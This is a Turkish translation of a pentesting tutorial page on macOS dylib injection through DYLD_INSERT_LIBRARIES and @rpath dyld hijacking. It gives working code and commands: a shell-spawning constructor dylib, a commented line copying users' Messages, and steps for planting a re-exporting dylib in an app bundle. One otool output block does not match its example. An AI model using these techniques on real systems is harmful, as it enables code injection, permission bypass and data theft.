# <span class="translation-source-anchor" id="macos-dyld-hijacking--dyld_insert_libraries"></span>macOS Dyld Ele Geçirme ve DYLD_INSERT_LIBRARIES

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="dyld_insert_libraries-basic-example"></span>DYLD_INSERT_LIBRARIES Temel örnek

Bir kabuk çalıştırmak için **enjekte edilecek kitaplık** :

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

Hedef alınacak ikili dosya:

```c
// gcc hello.c -o hello
#include <stdio.h>

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

Injection:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

## <span class="translation-source-anchor" id="dyld-hijacking-example"></span>Dyld Ele Geçirme Örneği

Hedef alınan savunmasız ikili dosya `/Applications/VulnDyld.app/Contents/Resources/lib/binary`.

{{#tabs}}
{{#tab name="entitlements"}}

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash">codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>[...]com.apple.security.cs.disable-library-validation[...]
</strong></code></pre>

{{#endtab}}

{{#tab name="LC_RPATH"}}

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

{{#endtab}}

{{#tab name="@rpath"}}

```bash
# Check libraries loaded using @rpath and the versions used
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

{{#endtab}}
{{#endtabs}}

Önceki bilgilerden, **yüklenen kitaplıkların imzasını denetlemediğini** ve **şu konumdan bir kitaplık yüklemeye çalıştığını** biliyoruz:

- `/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib`
- `/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib`

Ancak ilki mevcut değil:

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

Dolayısıyla ele geçirmek mümkün! Meşru kitaplığı yeniden dışa aktararak, **rastgele bir kod çalıştıran ve aynı işlevleri dışa aktaran** bir kitaplık oluşturun. Beklenen sürümlerle derlemeyi de unutmayın:

```objectivec:lib.m
#import <Foundation/Foundation.h>

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"[+] dylib hijacked in %s", argv[0]);
}
```

Derleyin:

```bash
gcc -dynamiclib -current_version 1.0 -compatibility_version 1.0 -framework Foundation /tmp/lib.m -Wl,-reexport_library,"/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" -o "/tmp/lib.dylib"
# Note the versions and the reexport
```

Kitaplıkta oluşturulan yeniden dışa aktarma yolu yükleyiciye göredir; bunu dışa aktarılacak kitaplığın mutlak yolu olarak değiştirelim:

```bash
#Check relative
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
         cmd LC_REEXPORT_DYLIB
         cmdsize 48
         name @rpath/libjli.dylib (offset 24)

#Change the location of the library absolute to absolute path
install_name_tool -change @rpath/lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" /tmp/lib.dylib

# Check again
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
          cmd LC_REEXPORT_DYLIB
      cmdsize 128
         name /Applications/Burp Suite Professional.app/Contents/Resources/jre.bundle/Contents/Home/lib/libjli.dylib (offset 24)
```

Son olarak dosyayı **ele geçirilen konuma** kopyalamanız yeterli:

```bash
cp lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib"
```

Ardından ikili dosyayı **çalıştırın** ve **kitaplığın yüklendiğini** kontrol edin:

<pre class="language-context"><code class="lang-context">"/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>2023-05-15 15:20:36.677 binary[78809:21797902] [+] dylib hijacked in /Applications/VulnDyld.app/Contents/Resources/lib/binary
</strong>Usage: [...]
</code></pre>

> [!TIP]
> Telegram'ın kamera izinlerini kötüye kullanmak için bu güvenlik açığından nasıl yararlanılacağına dair güzel bir yazıya [https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/) <sup>[[1]](#references)</sup> adresinden ulaşabilirsiniz.

## <span class="translation-source-anchor" id="bigger-scale"></span>Daha Büyük Ölçek

Beklenmeyen ikili dosyalara kitaplık enjekte etmeyi denemeyi planlıyorsanız, kitaplığın bir sürece ne zaman yüklendiğini öğrenmek için olay iletilerini inceleyebilirsiniz (bu durumda printf'i ve `/bin/bash` çalıştırmasını kaldırın).

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [CVE-2023-26818 - macOS'ta Telegram ile TCC'yi Atlama](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)

{{#include ../../../../banners/hacktricks-training.md}}
